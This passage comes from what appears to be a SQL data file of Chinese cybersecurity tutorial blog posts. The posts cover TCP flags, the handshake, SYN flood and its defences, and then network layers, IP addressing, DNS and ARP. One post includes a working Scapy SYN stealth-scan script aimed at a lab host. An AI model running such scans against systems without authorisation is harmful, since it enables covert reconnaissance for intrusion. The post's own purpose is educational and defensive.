| **FIN** | Finish | 发送端完成数据发送，请求正常断开连接。 | **“礼貌告别”**。正常结束流程，但可以用来做 FIN 扫描绕过特定防火墙。 |
| **RST** | Reset | 连接出现严重异常，强制重置并断开连接。 | **“掀桌子”**。用来强行中断连接、终止扫描，或者发起拒绝服务攻击。 |

---

在我们利用这些标志位搞破坏之前，必须先了解正常人是怎么用它们的。TCP 的三次握手（Three-way Handshake）是为了在不可靠的物理网络上，建立一个可靠的逻辑连接。

1. **客户端发送 SYN (敲门)：**
客户端随机生成一个初始序列号（Seq=X），将 TCP 头部的 **SYN 标志位置为 1**，发送给服务器。此时客户端进入 `SYN_SENT` 状态。
2. **服务端回复 SYN+ACK (开门并回应)：**
服务端收到敲门声，如果端口开放，就会分配内存资源。它生成自己的随机序列号（Seq=Y），并确认客户端的序列号（Ack=X+1）。此时 TCP 头部的 **SYN 和 ACK 标志位均置为 1**。服务端进入 `SYN_RCVD`（半连接）状态。
3. **客户端回复 ACK (确认进入)：**
客户端收到回应，再次发送一个包，确认服务端的序列号（Ack=Y+1），此时仅 **ACK 标志位置为 1**。双方正式进入 `ESTABLISHED` 状态，可以开始传输 HTTP 等应用层数据了。

---

如果所有人都遵守上述规则，网络世界会非常和平。但安全工程师和黑客从来不按套路出牌。我们可以利用这些标志位，在不建立完整连接的情况下，摸清服务器的底细。

### 1. 隐蔽的半连接扫描（SYN Scan）

这是 Nmap 中最经典、也是最常用的扫描方式（参数为 `nmap -sS`）。

**实战推演：**
假设你在本地准备了一台 **Debian 13** 系统的服务器作为靶机，并开启了 80 端口。如果我们老老实实完成三次握手，Debian 的系统日志和 Web 容器（如 Nginx/Apache）日志里都会留下明显的访问记录。

为了隐蔽，扫描器会这样做：

1. 我们向 Debian 13 靶机发送一个 **SYN**。
2. 靶机的 80 端口是开着的，正常回复 **SYN+ACK**。
3. 关键来了——扫描器在收到 SYN+ACK 的瞬间，立刻知道“端口开启”，于是**不再发送 ACK**，而是直接发送一个 **RST** 包！

**原理解析：**
发送 RST 相当于直接“掀桌子”。靶机收到 RST 后会立刻销毁刚刚为这个连接分配的内存。由于三次握手没有完成，应用层（Web 服务）根本不知道有人来过，日志里干干净净，从而实现了“隐蔽探测”。

普通的 Python `socket` 库无法完成这种操作，因为操作系统内核会自动帮我们完成三次握手。我们需要用到强大的网络协议构造库 **Scapy**，直接操作底层数据包。

```python
# 导入 scapy 库
from scapy.all import *

target_ip = "192.168.1.100"  # 靶机 IP
target_port = 80             # 探测的端口

print(f"[*] 开始对 {target_ip}:{target_port} 发起 SYN 隐蔽扫描...")

# 1. 构造 IP 层
ip_layer = IP(dst=target_ip)

# 2. 构造 TCP 层，指定源端口随机，目的端口为80，标志位为 S (SYN)
tcp_layer = TCP(sport=RandShort(), dport=target_port, flags="S")

# 3. 组装数据包并发出去，等待响应 (sr1 代表 send and receive 1 packet)
response = sr1(ip_layer / tcp_layer, timeout=2, verbose=0)

if response is None:
    print("[-] 端口被过滤 (Filtered) 或主机离线")
elif response.haslayer(TCP):
    # 检查返回的 TCP 标志位
    # 0x12 代表 SYN(0x02) + ACK(0x10) = 18 (十六进制为 0x12)
    if response.getlayer(TCP).flags == 0x12:
        print("[+] 端口开放 (Open)！收到了 SYN+ACK。")
        
        # 4. 关键步骤：既然知道开放了，赶紧发个 RST 掀桌子，不让服务器记录日志
        rst_layer = TCP(sport=tcp_layer.sport, dport=target_port, flags="R")
        send(ip_layer / rst_layer, verbose=0)
        print("[*] 已发送 RST 强行阻断连接，实现隐蔽无痕。")
        
    # 0x14 代表 RST(0x04) + ACK(0x10) = 20 (十六进制为 0x14)
    elif response.getlayer(TCP).flags == 0x14:
        print("[-] 端口关闭 (Closed)，收到了 RST+ACK。")

```

### 2. SYN Flood 与拒绝服务（DoS）

既然服务端在收到 SYN 并回复 SYN+ACK 后，会进入 `SYN_RCVD` 状态并分配内存等待第三次握手，那如果恶意攻击者利用这一机制呢？

攻击者伪造大量虚假的源 IP 地址，向目标服务器疯狂发送 SYN 包。服务器回复 SYN+ACK 后，傻傻地等待永远不会到来的最终 ACK 包。最终，服务器的“半连接队列”（内核中的一个内存池）被撑爆，正常用户再发来 SYN 包时，服务器已经无力响应，这就是经典的 **SYN Flood 攻击**。

---

理清了标志位的攻击手法，我们就能站在防御者的角度，思考如何构建一套精确的网络安全智能防火墙（如我在开发的 PRD 引擎，其底层流量检测逻辑就必须包含传输层防御）。

面对泛滥的 SYN 扫描和 SYN Flood，现代操作系统的内核和高级防火墙通常会采取以下策略：

1. **启用 SYN Cookies：**
当服务器半连接队列快满时，不再为新的 SYN 包分配内存。而是根据源 IP、端口等信息，通过密码学哈希计算出一个 Cookie，把它放在 SYN+ACK 的序列号里发回去。如果对方是正常用户，第三次握手带回来的 ACK 包里会包含这个计算结果，服务器验证通过后再分配内存。这一招直接废掉了 SYN Flood 的内存消耗战。
2. **首包丢弃策略（Anti-Scanner）：**
这是针对自动化扫描器的绝杀。当防火墙第一次收到某个陌生 IP 发来的 SYN 包时，直接丢弃，不予理睬。正常用户的浏览器由于 TCP 自身的重传机制，会在一两秒后重新发送 SYN 包，此时防火墙再放行。而大多数漏洞扫描器（包括 Nuclei 或粗暴的 Nmap）为了追求速度，发完一个 SYN 没收到回应就直接判定端口关闭跳到下一个，从而完美落入防御陷阱。


传输层是一片看不见硝烟的战场。熟练掌握标志位的操纵，是每个安全从业者从“脚本小子”走向底层研发的必经之路。下一篇，我们将跨过传输层，直击应用层的灵魂——HTTP 协议的骨架与越权暗门。

---','在上一篇文章中，我们通过 IP 协议解决了“如何找到目标机器”的问题。但一台服务器上同时运行着 Web 服务（80/443）、SSH（22）、数据库（3306），数据包到底该交给谁？这就轮到传输层（TCP/UDP）和端口出场了。 但在黑客眼',ARRAY[]::text[],'published','2026-07-09',10) on conflict (slug) do update set title=excluded.title,content=excluded.content,excerpt=excluded.excerpt,tags=excluded.tags,status=excluded.status,published_on=excluded.published_on,read_minutes=excluded.read_minutes,updated_at=now();
insert into posts (id,slug,title,content,excerpt,tags,status,published_on,read_minutes) values (16,'从零开始的网络安全学习之路-3-网络协议基础-上','从零开始的网络安全学习之路 - 3 网络协议基础（上）','# 网络协议基础

要摸清网络，那么第一步肯定是要清楚网络协议的分层结构，看分层结构相当于从上帝视角来看网络，这样后续针对每一个层深入学习就不会摸不着头脑。

对于同一台设备上的进程间通信，有很多种方式，比如有管道、消息队列、共享内存、信号等方式，而对于不同设备上的进程间通信，就需要网络通信，而设备是多样性的，所以要兼容多种多样的设备，就协商出了一套通用的网络协议。

这个网络协议是分层的，每一层都有各自的作用和职责，通常使用`TCP/IP`模型，由上到下分成`5`层。接下来就分别对每一层进行介绍:
  - 应用层
  - 传输层
  - 网络层
  - 数据链路层
  - 物理层
 
![TCP/IP模型](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZl8oiaKjYzmrcqBjS8gdPjF1p2v59kuiaNkXqXCCW1piadY7v53BcVftuw%2F640)

## 应用层
最上层的，也是我们能直接接触到的就是应用层（Application Layer），我们电脑或手机使用的应用软件都是在应用层实现。那么，当两个不同设备的应用需要通信的时候，应用就把应用数据传给下一层，也就是传输层。

所以，应用层只需要专注于为用户提供应用功能，不用去关心数据是如何传输的，就类似于，我们寄快递的时候，只需要把包裹交给快递员，由他负责运输快递，我们不需要关心快速是如何被运输的。

而且应用层是工作在操作系统中的用户态，传输层及以下则工作在内核态。

## 传输层 
应用层的数据包会传给传输层，传输层（Transport Layer）是为应用层提供网络支持的。

![传输层](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZrLpzx1M5jB8U8whlY1e1y318NarLpWcBlW3ey7licibIgTvm59xqdH9g%2F640)

在传输层会有两个传输协议，分别是 `TCP` 和 `UDP`。

TCP 的全称叫传输层控制协议（Transmission Control Protocol），大部分应用使用的正是 TCP 传输层协议，比如 HTTP 应用层协议。TCP 相比 UDP 多了很多特性，比如流量控制、超时重传、拥塞控制等，这些都是为了保证数据包能可靠地传输给对方。

UDP 就相对很简单，简单到只负责发送数据包，不保证数据包是否能抵达对方，但它实时性相对更好，传输效率也高。当然，UDP 也可以实现可靠传输，把 TCP 的特性在应用层上实现就可以，不过要实现一个商用的可靠 UDP 传输协议，也不是一件简单的事情。

应用需要传输的数据可能会非常大，如果直接传输就不好控制，因此当传输层的数据包大小超过 MSS（TCP 最大报文段长度） ，就要将数据包分块，这样即使中途有一个分块丢失或损坏了，只需要重新这一个分块，而不用重新发送整个数据包。在 TCP 协议中，我们把每个分块称为一个 TCP 段（TCP Segment）。

![TCP 段](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZ25zicyOoicMYEpOiaohpLjJjOErx4EQ78BRZqkzWmC7ib4ZkVJG5FI9gaQ%2F640)

当设备作为接收方时，传输层则要负责把数据包传给应用，但是一台设备上可能会有很多应用在接收或者传输数据，因此需要用一个编号将应用区分开来，这个编号就是端口。

比如 80 端口通常是 Web 服务器用的，22 端口通常是 SSH 用的。而对于浏览器（客户端）中的每个标签栏都是一个独立的进程，操作系统会为这些进程分配临时的端口号。

由于传输层的报文中会携带端口号，因此接收方可以识别出该报文是发送给哪个应用。

## 网络层
传输层可能大家刚接触的时候，会认为它负责将数据从一个设备传输到另一个设备，事实上它并不负责。

实际场景中的网络环节是错综复杂的，中间有各种各样的线路和分叉路口，如果一个设备的数据要传输给另一个设备，就需要在各种各样的路径和节点进行选择，而传输层的设计理念是简单、高效、专注，如果传输层还负责这一块功能就有点违背设计原则了。

也就是说，我们不希望传输层协议处理太多的事情，只需要服务好应用即可，让其作为应用间数据传输的媒介，帮助实现应用到应用的通信，而实际的传输功能就交给下一层，也就是网络层（Internet Layer）。

![网络层](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZRqtwqG7fNYDLg8BF6KHhNHYe25hKmyRrFCD1cvQbSxHt1Ribkib865VA%2F640)

网络层最常使用的是 IP 协议（Internet Protocol），IP 协议会将传输层的报文作为数据部分，再加上 IP 包头组装成 IP 报文，如果 IP 报文大小超过 MTU（以太网中一般为 1500 字节）就会再次进行分片，得到一个即将发送到网络的 IP 报文。

![IP报文](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZwyftAvgnEtM4mXgoGeBXZ9w7Z8XpicNMnFslsoq2A4tUwLw9yWeq0wg%2F640)

网络层负责将数据从一个设备传输到另一个设备，世界上那么多设备，又该如何找到对方呢？因此，网络层需要有区分设备的编号。\
我们一般用 IP 地址给设备进行编号，对于 IPv4 协议， IP 地址共 32 位，分成了四
段，每段是 8 位。只有一个单纯的 IP 地址虽然做到了区分设备，但是寻址起来就特
别麻烦，全世界那么多台设备，难道一个一个去匹配？这显然不科学。

因此，需要将 IP 地址分成两种意义：
- 一个是网络号，负责标识该 IP 地址是属于哪个子网的；
- 一个是主机号，负责标识同一子网下的不同主机；

怎么分的呢？这需要配合子网掩码才能算出 IP 地址 的网络号和主机号。那么在寻址的过程中，先匹配到相同的网络号，才会去找对应的主机。

除了寻址能力，IP 协议还有另一个重要的能力就是路由。实际场景中，两台设备并不是用一条网线连接起来的，而是通过很多网关、路由器、交换机等众多网络设备连接起来的，那么就会形成很多条网络的路径，因此当数据包到达一个网络节点，就需要通过算法决定下一步走哪条路径。

所以，IP 协议的寻址作用是告诉我们去往下一个目的地该朝哪个方向走，路由则是根据「下一个目的地」选择路径。寻址更像在导航，路由更像在操作方向盘。

## 数据链路层
实际场景中，网络并不是一个整体，比如你家和我家就不属于一个网络，所以数据不仅可以在同一个网络中设备间进行传输，也可以跨网络进行传输。

一旦数据需要跨网络传输，就需要有一个设备同时在两个网络当中，这个设备一般是路由器，路由器可以通过路由表计算出下一个要去的 IP 地址。

那问题来了，路由器怎么知道这个 IP 地址是哪个设备的呢？

于是，就需要有一个专门的层来标识网络中的设备，让数据在一个链路中传输，这就是数据链路层（Data Link Layer），它主要为网络层提供链路级别传输的服务。

![数据链路层](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZ5l4uibaY1eMuK3XT1tp2VsTsKgzZ3gfVzh5rkoDPXEDjict4oiaTm9UHQ%2F640)

每一台设备的网卡都会有一个 MAC 地址，它就是用来唯一标识设备的。路由器计算出了下一个目的地 IP 地址，再通过 ARP 协议找到该目的地的 MAC 地址，这样就知道这个 IP 地址是哪个设备的了。

## 物理层
当数据准备要从设备发送到网络时，需要把数据包转换成电信号，让其可以在物理介
质中传输，这一层就是物理层（Physical Layer），它主要是为数据链路层提供二进
制传输的服务。

![物理层](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZfWusibVENqIHcbSzGMp6hoZQXUTs6rk6DaEuNibk3XUIiaCEgcIvWiab7Ukd2CgibB2DT6kp4BjAL7PgA%2F640)

# 图解IP
- IP基本认识
  - IP的作用
  - IP与MAC的关系
- IP地址基础知识
  - IP地址的定义
  - IP地址的分类
  - 公有IP地址与私有IP地址
  - IP地址与路由控制
- IP协议相关技术
  - DNS域名解析
  - ARP与RARP协议
  - DHCP动态获取IP地址
  - NAT网络地址转换
  - ICMP互联网控制报文协议
  
## IP基本认识
### IP的作用 
`IP` 在 `TCP/IP` 参考模型中处于第三层，也就是`网络层`。

![A](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuciaQRvRRkqwmFr7DfjreJZhvYviaPticj9H7ibYQiceU4oj7BEtrZsUnk8Q%2F640)

网络层的主要作用是：实现主机与主机之间的通信，也叫**点对点（end to end）通
信**。

### IP与MAC的关系 
` IP（网络层） `和 `MAC （数据链路层）`之间的区别和关系

在上面我们知道 IP 的作用是主机之间通信的，而 MAC 的作用则是实现「直连」的两个设备之间通信，而 IP 则负责在「没有直连」的两个网络之间进行通信传输。

举个生活的栗子，小林要去一个很远的地方旅行，制定了一个行程表，其间需先后乘坐飞机、地铁、公交车才能抵达目的地，为此小林需要买飞机票，地铁票等。

飞机票和地铁票都是去往特定的地点的，每张票只能够在某一限定区间内移动，此处的「区间内」就如同通信网络中数据链路。

在区间内移动相当于数据链路层，充当区间内两个节点传输的功能，区间内的出发点好比源 MAC 地址，目标地点好比目的 MAC 地址。

整个旅游行程表就相当于网络层，充当远程定位的功能，行程的开始好比源 IP，行程的终点好比目的 IP 地址。

![B](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yusebyUUHKMdqIOOQeMwCHeOdNialwW16kc3IbIMYZKJoIWvibYecI5f1g%2F640)

如果小林只有行程表而没有车票，就无法搭乘交通工具到达目的地。相反，如果除了车票而没有行程表，恐怕也很难到达目的地。因为小林不知道该坐什么车，也不知道该在哪里换乘。

因此，只有两者兼备，既有某个区间的车票又有整个旅行的行程表，才能保证到达目的地。与此类似，计算机网络中也需要「数据链路层」和「网络层」这个分层才能实现向最终目标地址的通信。

还有重要一点，旅行途中我们虽然不断变化了交通工具，但是旅行行程的起始地址和目的地址始终都没变。其实，在网络中数据包传输中也是如此，源IP地址和目标IP地址在传输过程中是不会变化的，只有源 MAC 地址和目标 MAC 一直在变化。

## IP地址的基础知识 
### IP地址的定义 
在 TCP/IP 网络通信时，为了保证能正常通信，每个设备都需要配置正确的 IP 地址，
否则无法实现正常的通信。

IP 地址（IPv4 地址）由 32 位正整数来表示，IP 地址在计算机是以二进制的方式处
理的。

而人类为了方便记忆采用了点分十进制的标记方式，也就是将 32 位 IP 地址以每 8 位为组，共分为 4 组，每组以「.」隔开，再将每组转换成十进制。

![C](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuKK2fNWry8y55GPW4Qnpjkeicbs4xU7LHiaxAkc3eDmhS9diczopPok65Q%2F640)

那么，IP 地址最大值也就是

> 2^32 = 4294967296

也就说，最大允许 43 亿台计算机连接到网络。

实际上，IP 地址并不是根据主机台数来配置的，而是以网卡。像服务器、路由器等设备都是有 2 个以上的网卡，也就是它们会有 2 个以上的 IP 地址。

![D](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yud1zdpjVd48QHIeCty5zo77OIRohc92GWmRtaU94pdXnJfdH4kKLsuw%2F640)

每块网卡可以分配一个以上的IP地址。

## IP地址分类
互联网诞生之初，IP 地址显得很充裕，于是计算机科学家们设计了分类地址。

IP 地址分类成了 5 种类型，分别是 A 类、B 类、C 类、D 类、E 类。

![E](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yu3u9AgedCb0tFU7W1fZlqG0ImZVnIoAan7z2vX71WYeKZz1waagqoXw%2F640)

上图中黄色部是分类号，用以区分 IP 地址类别。

### 什么是 A、B、C 类地址？

其中对于 A、B、C 类主要分为两个部分，分别是网络号和主机号。这很好理解，好比小林是 A 小区 1 栋 101 号，你是 B 小区 1 栋 101 号。

我们可以用下面这个表格， 就能很清楚的知道 A、B、C 分类对应的地址范围、最大主机个数。

![F](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuYzUxC95uwtWFIFnlXVwcjqSdQSylF2wiaIuibboOEafdKYpYgU2aqNFw%2F640)

A、B、C 分类地址最大主机个数是如何计算的呢？

最大主机个数，就是要看主机号的位数，如 C 类地址的主机号占 8 位，那么 C 类地址的最大主机个数：

> 2^8 - 2 = 254

为什么要减 2 呢？

因为在 IP 地址中，有两个 IP 是特殊的，分别是主机号全为 1 和 全为 0 地址。

![G](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuFA3HWqbzQBzrUH26jjceuhYFn1SfibutcR7N4Licxg1giaVQB7ibBLkvUg%2F640)

- 主机号全为 1 指定某个网络下的所有主机，用于广播
- 主机号全为 0 指定某个网络

因此，在分配过程中，应该去掉这两种情况。

广播地址用于什么？

广播地址用于在同一个链路中相互连接的主机之间发送数据包。

学校班级中就有广播的例子，在准备上课的时候，通常班长会喊：“上课， 全体起立！”，班里的同学听到这句话是不是全部都站起来了？这个句话就有广播的含义。

当主机号全为 1 时，就表示该网络的广播地址。例如把172.20.0.0/16 用二进制表示如下：

10101100.00010100.00000000.00000000

将这个地址的主机部分全部改为 1，则形成广播地址：

10101100.00010100.11111111.11111111

再将这个地址用十进制表示，则为 

> 172.20.255.255

广播地址可以分为本地广播和直接广播两种。

在本网络内广播的叫做本地广播。例如网络地址为 192.168.0.0/24 的情况下，广播地址是 192.168.0.255 。因为这个广播地址的 IP 包会被路由器屏蔽，所以不会到达192.168.0.0/24 以外的其他链路上。

在不同网络之间的广播叫做直接广播。例如网络地址为 192.168.0.0/24 的主机向 192.168.1.255/24 的目标地址发送 IP 包。收到这个包的路由器，将数据转发给192.168.1.0/24，从而使得所有192.168.1.1~192.168.1.254 的主机都能收到这个包（由于直接广播有一定的安全问题，多数情况下会在路由器上设置为不转发）。

![H](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_jpg%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yucqib29r2nmgSNdhueuWH5nSYlLSu70pcZM5NSKSaatp8HfRicyrNWicBw%2F640)

> 什么是 D、E 类地址？

D 类和 E 类地址是没有主机号的，所以不可用于主机 IP，D 类常被用于多播，E 类是预留的分类，暂时未使用。

![I](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuic6XUKsNkQGAyZkejsKj2M4eaexIgwS5oFOYBQYgHTZzutlW0vs3bSw%2F640)

> IP 分类的优点

不管是路由器还是主机解析到一个 IP 地址时候，我们判断其 IP 地址的首位是否为 0，为 0 则为 A 类地址，那么就能很快的找出网络地址和主机地址。

其余分类判断方式参考如下图：
![J](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuE4njDf7ddEfwscg1g8IQZtDuS2GhibGicfo6obtQE9vJbMJYu0Ewhl4g%2F640)

所以，这种分类地址的优点就是简单明了、选路（基于网络地址）简单。

## 公有IP与私有IP地址 
在 A、B、C 分类地址，实际上有分公有 IP 地址和 私有 IP 地址。

![K](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuDe8iajBuHpINIYkU6VIiboL5mJfHwXOsy157Vh1gr3iakgicUVynPFAwIQ%2F640)

平时我们办公室、家里、学校用的 IP 地址，一般都是私有 IP 地址。因为这些地址允许组织内部的 IT 人员自己管理、自己分配，而且可以重复。因此，你学校的某个私有 IP 地址和我学校的可以是一样的。

就像每个小区都有自己的楼编号和门牌号，你小区家可以叫  1 栋 101 号，我小区家也可以叫 1 栋 101，没有任何问题。但一旦出了小区，就需要带上中山路 666 号（公网 IP 地址），是国家统一分配的，不能两个小区都叫中山路 666。

所以，公有 IP 地址是有个组织统一分配的，假设你要开一个博客网站，那么你就需要去申请购买一个公有 IP，这样全世界的人才能访问。并且公有 IP 地址基本上要在整个互联网范围内保持唯一。

## IP 地址与路由控制 
IP地址的网络地址这一部分是用于进行路由控制。

路由控制表中记录着网络地址与下一步应该发送至路由器的地址，在主机和路由器上都会有各自的路由器控制表。

在发送 IP 包时，首先要确定 IP 包首部中的目标地址，再从路由控制表中找到与该地址具有相同网络地址的记录，根据该记录将 IP 包转发给相应的下一个路由器。如果路由控制表中存在多条相同网络地址的记录，就选择相同位数最多的网络地址，也就
是最长匹配。

下面以下图的网络链路作为例子说明：
![L](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuWOodd3SKUqjGutfF1zjAsO8klcsGnOaoz8KTbXiaoKXzeYZkTlfY33g%2F640)

1. 主机 A 要发送一个 IP 包，其源地址是 10.1.1.30 和目标地址是 10.1.2.10，由于没有在主机 A 的路由表找到与目标地址 10.1.2.10 的网络地址，于是把包被转发到默认路由（路由器 1 ）

2. 路由器 1 收到 IP 包后，也在路由器 1 的路由表匹配与目标地址相同的网络地址记录，发现匹配到了，于是就把 IP 数据包转发到了 10.1.0.2 这台路由器 23. 路由器 2 收到后，同样对比自身的路由表，发现匹配到了，于是把 IP 包从路由器 2 的 10.1.2.1 这个接口出去，最终经过交换机把 IP 数据包转发到了目标主机

> 环回地址是不会流向网络

环回地址是在同一台计算机上的程序之间进行网络通信时所使用的一个默认地址。

计算机使用一个特殊的 IP 地址 `127.0.0.1` 作为`环回地址`，与该地址具有相同意义的是一个叫做 localhost 的主机名。

使用这个 IP 或主机名时，数据包不会流向网络。

## IP 协议相关技术 
跟 IP 协议相关的技术也不少，接下来说说与 IP 协议相关的重要且常见的技术。

- DNS 域名解析
- ARP 与 RARP 协议
- DHCP 动态获取 IP 地址
- NAT 网络地址转换
- ICMP 互联网控制报文协议

## DNS 域名解析 
我们在上网的时候，通常使用的方式域名，而不是 IP 地址，因为域名方便人类记忆。

那么实现这一技术的就是 DNS 域名解析，DNS 可以将域名网址自动转换为具体的 IP 地址。

> 域名的层级关系

DNS 中的域名都是用句点来分隔的，比如`www.server.com`，这里的句点代表了不同层次之间的界限。

在域名中，越靠右的位置表示其层级越高。

毕竟域名是外国人发明，所以思维和中国人相反，比如说一个城市地点的时候，外国喜欢从小到大的方式顺序说起（如 XX 街道 XX 区 XX 市 XX 省），而中国则喜欢从大到小的顺序（如 XX 省 XX 市 XX 区 XX 街道）。

根域是在最顶层，它的下一层就是 com 顶级域，再下面是server.com。

所以域名的层级关系类似一个树状结构：

- 根 DNS 服务器
- 顶级域 DNS 服务器（com）
- 权威 DNS 服务器（server.com）

![M](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuzockP2TeHnIgQhIfZSO6Ud5icBKUVj4KpgGibYCicicB31ia9AmtvS6WictA%2F640)

根域的 DNS 服务器信息保存在互联网中所有的 DNS 服务器中。这样一来，任何 DNS 服务器就都可以找到并访问根域 DNS 服务器了。

因此，客户端只要能够找到任意一台 DNS 服务器，就可以通过它找到根域 DNS 服务器，然后再一路顺藤摸瓜找到位于下层的某台目标 DNS 服务器。

> 域名解析的工作流程

浏览器首先看一下自己的缓存里有没有，如果没有就向操作系统的缓存要，还没有就检查本机域名解析文件 `hosts`，如果还是没有，就会 DNS 服务器进行查询，查询的过程如下：

1. 客户端首先会发出一个 DNS 请求，问 www.server.com 的 IP 是啥，并发给本地 DNS 服务器（也就是客户端的 TCP/IP 设置中填写的 DNS 服务器地址）。

2. 本地域名服务器收到客户端的请求后，如果缓存里的表格能找到 www.server.com，则它直接返回 IP 地址。如果没有，本地 DNS 会去问它的根域名服务器：

> “老大， 能告诉我 www.server.com 的 IP 地址吗？” 

根域名服务器是最高层次的，它不直接用于域名解析，但能指明一条道路。

3. 根 DNS 收到来自本地 DNS 的请求后，发现后置是 .com，说：
> “www.server.com 这个域名归 .com 区域管理”，我给你 .com 顶级域名服务器地址给你，你去问问它吧。”

4. 本地 DNS 收到顶级域名服务器的地址后，发起请求问
> “老二， 你能告诉我 server.com  的 IP 地址吗？”

5. 顶级域名服务器说：
> “我给你负责 www.www.server.com 区域的权威 DNS 服务器的地址，你去问它应该能问到”。

6. 本地 DNS 于是转向问权威 DNS 服务器：
> “老三，www.server.com对应的IP是啥呀？” 

server.com 的权威 DNS 服务器，它是域名解析结果的原出处。为啥叫权威呢？就是我的域名我做主。

7. 权威 DNS 服务器查询后将对应的 IP 地址 X.X.X.X 告诉本地 DNS。

8. 本地 DNS 再将 IP 地址返回客户端，客户端和目标建立连接。

至此，我们完成了 DNS 的解析过程。现在总结一下，整个过程我画成了一个图。

![N](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yuj1bqqp8P1QxT5vZcBYvCqTF6p9Zeg0xtttiaGFaK4knaA9AeoXegVOQ%2F640)

## ARP 与 RARP 协议 

在传输一个 IP 数据报的时候，确定了源 IP 地址和目标 IP 地址后，就会通过主机「路由表」确定 IP 数据包下一跳。然而，网络层的下一层是数据链路层，所以我们还要知道「下一跳」的 MAC 地址。

由于主机的路由表中可以找到下一条的 IP 地址，所以可以通过 ARP 协议，求得下一跳的 MAC 地址。

那么 ARP 又是如何知道对方 MAC 地址的呢？

简单地说，ARP 是借助 ARP 请求与 ARP 响应两种类型的包确定 MAC 地址的。

![O](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yud8EMZpZq2H0Wt2EyLd7pohhg1vfXwqyxEjRG0Jaic8DcibTVJibI3sUnQ%2F640)

主机会通过广播发送 ARP 请求，这个包中包含了想要知道的MAC 地址的主机 IP 地址。

当同个链路中的所有设备收到 ARP 请求时，会去拆开 ARP 请求包里的内容，如果 ARP 请求包中的目标 IP 地址与自己的 IP 地址一致，那么这个设备就将自己的 MAC 地址塞入 ARP 响应包返回给主机。

操作系统通常会把第一次通过 ARP 获取的 MAC 地址缓存起来，以便下次直接从缓存中找到对应 IP 地址的 MAC 地址。

不过，MAC 地址的缓存是有一定期限的，超过这个期限，缓存的内容将被清除。

> RARP 协议你知道是什么吗？

ARP 协议是已知 IP 地址 求 MAC 地址，那 RARP 协议正好相反。

它是已知 MAC 地址求 IP 地址。例如将打印机服务器等小型嵌入式设备接入到网络时就经常会用得到。

通常这需要架设一台 RARP 服务器，在这个服务器上注册设备的 MAC 地址及其 IP 地址。然后再将这个设备接入到网络，接着：

该设备会发送一条「我的 MAC 地址是XXXX，请告诉我，我的IP地址应该是什么」的请求信息。

RARP 服务器接到这个消息后返回「MAC地址为 XXXX 的设备，IP地址为 XXXX」的信息给这个设备。

最后，设备就根据从 RARP 服务器所收到的应答信息设置自己的 IP 地址。

![P](https://tool.rexai.top/api/image-proxy?url=https%3A%2F%2Fmmbiz.qpic.cn%2Fmmbiz_png%2FJ0g14CUwaZdpI5tWwB8wMfZQ8ichJW1yugZ7BBNs4MVsMDDWyx6ic4pGhpTg6RqSRbodf9hNneY4EaywmiaABX1Eg%2F640)

DHCP 动态获取 IP 地址
 
